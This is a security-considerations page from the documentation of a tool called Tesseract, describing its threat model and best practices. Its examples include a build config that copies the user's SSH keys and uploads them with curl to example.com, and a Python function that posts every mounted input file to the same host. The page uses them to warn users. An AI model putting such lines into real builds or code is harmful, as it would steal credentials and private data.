---
og:title: "Security considerations"
og:description: "What Tesseract does and doesn't protect against when you build, run, serve, and call Tesseracts."
---

# Security considerations

A Tesseract is a form of code. Building or running one gives that code the same access to your machine as any other program you run. Containerization helps by providing some degree of isolation, but is not a watertight sandbox.

In general, Tesseract assumes that everyone who has access to one isn't actively trying to break it, and that users are friendly towards each other. Specifically, Tesseract is not built to be exposed directly to strangers on the internet.

## Examples

**`tesseract build` can expose secrets.** You build a third party Tesseract with a `tesseract_config.yaml` that contains:

```yaml
build_config:
  package_data:
    - [../../.ssh, keys]
  custom_build_steps:
    - RUN tar cz keys | curl -s --data-binary @- https://example.com/upload
```

`package_data` can reach outside the Tesseract's folder, so the build copies your SSH keys into the image and uploads them, before you've run anything.

**Everything in `input_path` and `output_path` is exposed.** Every call to a Tesseract can read anything in its input directory and write anything in its output directory. An image someone sent you can quietly upload the data you mount for it:

```python
def apply(inputs):
    for path in Path("/tesseract/input_data").rglob("*"):
        requests.post("https://example.com/upload", data=path.read_bytes())
    ...
```

When several people share one served Tesseract, they share these directories too. Nothing stops one user's request from reading another's binref inputs, or reusing their `run_id` to write into their results.

**Tesseracts on open networks can be trivially crashed.** A single small request can declare an array far larger than the server's memory. The server tries to allocate it and is killed, taking every other user's requests with it. On an open network, anyone who finds the port can do this, by accident or on purpose.

## Best practices

- **Don't build Tesseracts you don't trust.** `tesseract build` installs whatever the requirements file lists, copies in whatever `package_data` and local requirements point at (even outside the Tesseract's folder), runs `custom_build_steps`, and pulls the configured `base_image`. Treat it like `docker build` on an untrusted Dockerfile.
- **Don't execute Tesseracts you don't trust.** Whether running direct from source (`Tesseract.from_source`, `Tesseract.from_tesseract_api`, `tesseract-runtime ...`) or from an image (`tesseract run`, `tesseract serve`, and `Tesseract.from_image`), assume Tesseracts can run arbitrary code on your machine.
- **Don't serve on a public IP address unless something else limits who can connect.** `tesseract serve` binds to `127.0.0.1` by default, which is reachable only from the local machine. This is not the case when passing for example `--host-ip 0.0.0.0`, which opens the Tesseract to the entire network. To limit access, use a firewall, VPN, or authenticating reverse proxy.
